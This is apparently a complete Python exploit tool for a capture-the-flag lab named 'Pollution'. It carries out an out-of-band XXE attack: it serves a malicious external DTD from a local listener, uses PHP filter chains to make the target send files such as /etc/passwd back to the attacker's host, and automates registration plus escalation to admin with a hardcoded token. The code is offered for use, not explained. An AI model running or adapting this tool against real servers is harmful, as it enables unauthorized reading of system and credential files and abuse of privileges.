#!/usr/bin/env python3
"""
xxe_read.py - automated OOB XXE file reader for the Pollution lab.

What it does:
  1. Starts a local HTTP server that serves a malicious DTD and receives the
     exfiltrated base64 blob.
  2. Sends the XXE payload to the target's /api endpoint.
  3. Captures the base64, decodes it, and zlib-decompresses it (if requested).

It replaces the manual flow:
    send request -> copy base64 -> decode to compressed.bin -> python zlib

Authorized lab use only.

Examples:
    python3 xxe_read.py --url http://10.129.76.180 --auto-auth --path /etc/passwd
    python3 xxe_read.py --url http://10.129.76.180 --cookie 'PHPSESSID=...' --path /etc/passwd
    python3 xxe_read.py --url http://10.129.76.180 --cookie 'PHPSESSID=...' --path /var/www/developers/login --filter convert.base64-encode
    python3 xxe_read.py --target http://10.129.76.180/api --cookie 'PHPSESSID=...' --path /etc/passwd
    python3 xxe_read.py --url http://10.129.76.180 --cookie 'PHPSESSID=...' --path /etc/apache2/sites-enabled/developers.collect.htb.conf --out vhost.conf
    python3 xxe_read.py --decode-b64 'eJx...'
"""

import argparse
import base64
import queue
import socket
import sys
import threading
import urllib.parse
import zlib
from http.client import HTTPConnection, HTTPSConnection
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

LEAK_QUEUE = queue.Queue()
CONFIG = {}


def build_dtd(path: str, stream_filter: str, attacker_ip: str, port: int) -> str:
    """Build the external DTD that reads `path` and exfiltrates it to us."""
    if stream_filter:
        resource = f"php://filter/{stream_filter}/resource={path}"
    else:
        resource = f"file://{path}"

    # The inner %exfil entity is created via %eval (&#x25; is a literal '%').
    dtd = (
        f'<!ENTITY % file SYSTEM "{resource}">\n'
        f'<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM '
        f"'http://{attacker_ip}:{port}/leak?data=%file;'>\">\n"
        f"%eval;\n"
        f"%exfil;\n"
    )
    return dtd


class Handler(BaseHTTPRequestHandler):
    def _reply(self, code: int, body: bytes, ctype: str = "text/plain"):
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        if self.path.startswith("/dtd"):
            self._reply(200, CONFIG["dtd"].encode(), "application/xml")
            return

        if self.path.startswith("/leak"):
            raw = self.path.split("?", 1)[1] if "?" in self.path else ""
            if raw.startswith("data="):
                raw = raw[len("data="):]
            # Do not use parse_qs: it turns '+' into ' ', corrupting base64.
            value = urllib.parse.unquote(raw).replace(" ", "+")
            LEAK_QUEUE.put(value)
            self._reply(200, b"ok")
            return

        self._reply(404, b"not found")

    def log_message(self, fmt, *args):
        # Keep the console clean; set CONFIG['debug'] to enable.
        if CONFIG.get("debug"):
            sys.stderr.write("[http] " + (fmt % args) + "\n")


def local_ip_for(target_host: str) -> str:
    """Best-effort discovery of the IP the target can reach us on."""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect((target_host, 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except OSError:
        return "127.0.0.1"


def load_cookie(cookie: str, cookie_file: str) -> str:
    if cookie:
        return cookie
    if not cookie_file:
        return ""
    text = open(cookie_file, "r", errors="replace").read()
    stripped = text.strip()
    if stripped.startswith("PHPSESSID="):
        return stripped.splitlines()[0]
    # Netscape cookie jar: domain flag path secure expiry name value
    for line in text.splitlines():
        if not line.strip():
            continue
        # curl prefixes HttpOnly cookies with "#HttpOnly_".
        if line.startswith("#HttpOnly_"):
            line = line[len("#HttpOnly_"):]
        elif line.startswith("#"):
            continue
        parts = line.split("\t")
        if len(parts) >= 7 and parts[5] == "PHPSESSID":
            return f"PHPSESSID={parts[6]}"
    return ""


def decode_payload(b64: str, try_zlib: bool = True) -> bytes:
    """base64-decode and (optionally) zlib-decompress a leaked blob."""
    b64 = b64.strip()
    # Repair missing padding.
    pad = (-len(b64)) % 4
    if pad:
        b64 += "=" * pad
    raw = base64.b64decode(b64, validate=False)

    if try_zlib:
        # -15 = raw deflate (PHP zlib.deflate), 15 = zlib header, 31 = gzip.
        for wbits in (-15, 15, 31):
            try:
                return zlib.decompress(raw, wbits)
            except zlib.error:
                continue
        # If it was not actually compressed, fall through and return raw bytes.
    return raw


def send_xxe(target: str, host: str, cookie: str, attacker_ip: str, port: int,
             timeout: float) -> None:
    xml = (
        '<?xml version="1.0"?>\n'
        f'<!DOCTYPE root [<!ENTITY % remote SYSTEM '
        f'"http://{attacker_ip}:{port}/dtd">%remote;]>\n'
        '<root>'
        '<method>POST</method>'
        '<uri>/auth/register</uri>'
        '<user><username>u</username><password>p</password></user>'
        '</root>'
    )
    body = urllib.parse.urlencode({"manage_api": xml}).encode()
    parsed = urllib.parse.urlparse(target)
    path = parsed.path or "/"
    if parsed.query:
        path += "?" + parsed.query

    headers = {
        "Host": host,
        "Content-Type": "application/x-www-form-urlencoded",
        "User-Agent": "Mozilla/5.0",
        "Content-Length": str(len(body)),
    }
    if cookie:
        headers["Cookie"] = cookie

    if CONFIG.get("debug"):
        print("[debug] XML:\n" + xml)

    conn_cls = HTTPSConnection if parsed.scheme == "https" else HTTPConnection
    conn = conn_cls(parsed.hostname, parsed.port, timeout=timeout)
    try:
        conn.request("POST", path, body=body, headers=headers)
        resp = conn.getresponse()
        data = resp.read(2000)
        location = resp.getheader("Location", "")
        print(f"[*] target responded: HTTP {resp.status}"
              + (f" -> {location}" if location else ""))
        if CONFIG.get("debug") or resp.status >= 400:
            print("[*] response body:", data[:500])
        return resp.status, location
    except Exception as exc:
        print(f"[!] target request error: {exc}")
        return None, ""
    finally:
        conn.close()


def http_post_form(target: str, host: str, path: str, data: dict,
                   cookie: str = "", timeout: float = 10.0):
    """POST an application/x-www-form-urlencoded form to the target."""
    parsed = urllib.parse.urlparse(target)
    body = urllib.parse.urlencode(data).encode()
    headers = {
        "Host": host,
        "Content-Type": "application/x-www-form-urlencoded",
        "Content-Length": str(len(body)),
        "User-Agent": "Mozilla/5.0",
    }
    if cookie:
        headers["Cookie"] = cookie

    conn_cls = HTTPSConnection if parsed.scheme == "https" else HTTPConnection
    conn = conn_cls(parsed.hostname, parsed.port, timeout=timeout)
    try:
        conn.request("POST", path, body=body, headers=headers)
        resp = conn.getresponse()
        resp.read()
        return resp
    finally:
        conn.close()


def auto_auth(target: str, host: str, timeout: float, token: str,
              username: str = "", password: str = "Passw0rd!") -> str:
    """Register -> login -> promote to admin, and return a PHPSESSID cookie."""
    import random
    import re
    import string

    if not username:
        username = "hax" + "".join(
            random.choices(string.ascii_lowercase + string.digits, k=8)
        )

    print(f"[*] auto-auth user : {username}")

    resp = http_post_form(target, host, "/register",
                          {"username": username, "password": password},
                          timeout=timeout)
    print(f"[*] auto-auth register: HTTP {resp.status} "
          f"-> {resp.getheader('Location', '')}")

    resp = http_post_form(target, host, "/login",
                          {"username": username, "password": password},
                          timeout=timeout)
    print(f"[*] auto-auth login   : HTTP {resp.status} "
          f"-> {resp.getheader('Location', '')}")

    sid = ""
    for header in resp.msg.get_all("Set-Cookie") or []:
        match = re.search(r"PHPSESSID=([^;]+)", header)
        if match:
            sid = match.group(1)
    if not sid:
        print("[!] auto-auth failed: no PHPSESSID in login response")
        return ""

    resp = http_post_form(target, host, "/set/role/admin",
                          {"token": token},
                          cookie=f"PHPSESSID={sid}", timeout=timeout)
    location = resp.getheader("Location", "")
    print(f"[*] auto-auth promote : HTTP {resp.status} -> {location}")
    if location.rstrip("/") != "/admin":
        print("[!] promotion did not redirect to /admin; session may not be admin")

    return f"PHPSESSID={sid}"


def print_decoded(data: bytes, out_path: str) -> None:
    if out_path:
        with open(out_path, "wb") as fh:
            fh.write(data)
        print(f"[*] saved {len(data)} bytes to {out_path}")
        return
    sys.stdout.flush()
    sys.stdout.buffer.write(data)
    if not data.endswith(b"\n"):
        sys.stdout.buffer.write(b"\n")
    sys.stdout.buffer.flush()


def main() -> int:
    ap = argparse.ArgumentParser(
        description="Automated OOB XXE file read (base64 + zlib).",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__,
    )
    ap.add_argument("--url", "--base-url", dest="base_url",
                    default="http://10.129.76.180",
                    help="Target base URL, e.g. http://10.129.76.180 "
                         "(default: %(default)s)")
    ap.add_argument("--api-path", default="/api",
                    help="Path appended to --url (default: %(default)s)")
    ap.add_argument("--target", default="",
                    help="Full XXE endpoint; overrides --url/--api-path")
    ap.add_argument("--host", default="collect.htb",
                    help="Host header / vhost (default: %(default)s)")
    ap.add_argument("--cookie", default="",
                    help="Cookie header, e.g. 'PHPSESSID=...'")
    ap.add_argument("--cookie-file", default="",
                    help="File containing a cookie header or Netscape cookie jar")
    ap.add_argument("--auto-auth", action="store_true",
                    help="Register, login and promote to admin automatically "
                         "(ignores --cookie/--cookie-file)")
    ap.add_argument("--auth-token", default="ddac62a28254561001277727cb397baf",
                    help="Token used by /set/role/admin (default: %(default)s)")
    ap.add_argument("--auth-user", default="",
                    help="Username for --auto-auth (default: random)")
    ap.add_argument("--auth-pass", default="Passw0rd!",
                    help="Password for --auto-auth (default: %(default)s)")
    ap.add_argument("--path", default="/etc/passwd",
                    help="Remote file to read (default: %(default)s)")
    ap.add_argument("--filter", default="zlib.deflate/convert.base64-encode",
                    help="PHP filter chain (default: %(default)s); "
                         "use 'convert.base64-encode' for small files")
    ap.add_argument("--attacker-ip", default="",
                    help="IP the target should connect back to (auto-detected)")
    ap.add_argument("--port", type=int, default=9002,
                    help="Local listener port (default: %(default)s)")
    ap.add_argument("--timeout", type=float, default=20.0,
                    help="Timeout in seconds (default: %(default)s)")
    ap.add_argument("--out", default="",
                    help="Write decoded bytes to this file instead of stdout")
    ap.add_argument("--decode-b64", default="",
                    help="Decode this base64 blob and exit (offline mode)")
    ap.add_argument("--decode-file", default="",
                    help="Decode the base64 blob in this file and exit")
    ap.add_argument("--debug", action="store_true", help="Verbose output")
    args = ap.parse_args()

    CONFIG["debug"] = args.debug

    # Resolve the full endpoint: --target wins; otherwise --url + --api-path.
    if args.target:
        target = args.target
    else:
        base = args.base_url.rstrip("/")
        parsed_base = urllib.parse.urlparse(base)
        if parsed_base.path and parsed_base.path not in ("", "/"):
            # User passed a full URL such as http://IP/api; use it as-is.
            target = base
        else:
            target = base + args.api_path

    # Offline decode mode.
    if args.decode_b64 or args.decode_file:
        blob = args.decode_b64
        if args.decode_file:
            blob = open(args.decode_file, "r", errors="replace").read()
        data = decode_payload(blob, try_zlib=("zlib" in args.filter))
        print_decoded(data, args.out)
        return 0

    if args.auto_auth:
        cookie = auto_auth(target, args.host, args.timeout, args.auth_token,
                           username=args.auth_user, password=args.auth_pass)
        if not cookie:
            return 1
    else:
        cookie = load_cookie(args.cookie, args.cookie_file)
        if not cookie:
            print("[!] no cookie supplied; use --cookie, --cookie-file or --auto-auth")
            return 1

    target_host = urllib.parse.urlparse(target).hostname or args.host
    attacker_ip = args.attacker_ip or local_ip_for(target_host)

    CONFIG["dtd"] = build_dtd(args.path, args.filter, attacker_ip, args.port)

    try:
        server = ThreadingHTTPServer(("0.0.0.0", args.port), Handler)
    except OSError as exc:
        print(f"[!] cannot bind port {args.port}: {exc}")
        return 1

    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()

    print(f"[*] DTD listener : http://{attacker_ip}:{args.port}/dtd")
    print(f"[*] target       : {target}  (Host: {args.host})")
    print(f"[*] reading      : {args.path}")
    print(f"[*] filter       : {args.filter or 'none'}")
    if args.debug:
        print("[debug] DTD:\n" + CONFIG["dtd"])

    status, location = send_xxe(target, args.host, cookie, attacker_ip,
                                args.port, args.timeout)

    # A 302 means /api bounced us to the login/home page: the session is not
    # an authenticated admin, so the XML is never parsed.
    if status == 302:
        print(f"[!] /api redirected to {location or 'the login page'}")
        print("[!] Session is not an authenticated admin.")
        print("[!] Re-run with --auto-auth, or refresh --cookie/--cookie-file.")
        server.shutdown()
        return 1

    try:
        leak = LEAK_QUEUE.get(timeout=args.timeout)
    except queue.Empty:
        print("[!] no leak received before timeout")
        server.shutdown()
        return 1

    print(f"[*] received {len(leak)} base64 chars")
    data = decode_payload(leak, try_zlib=("zlib" in args.filter))
    print_decoded(data, args.out)
    server.shutdown()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
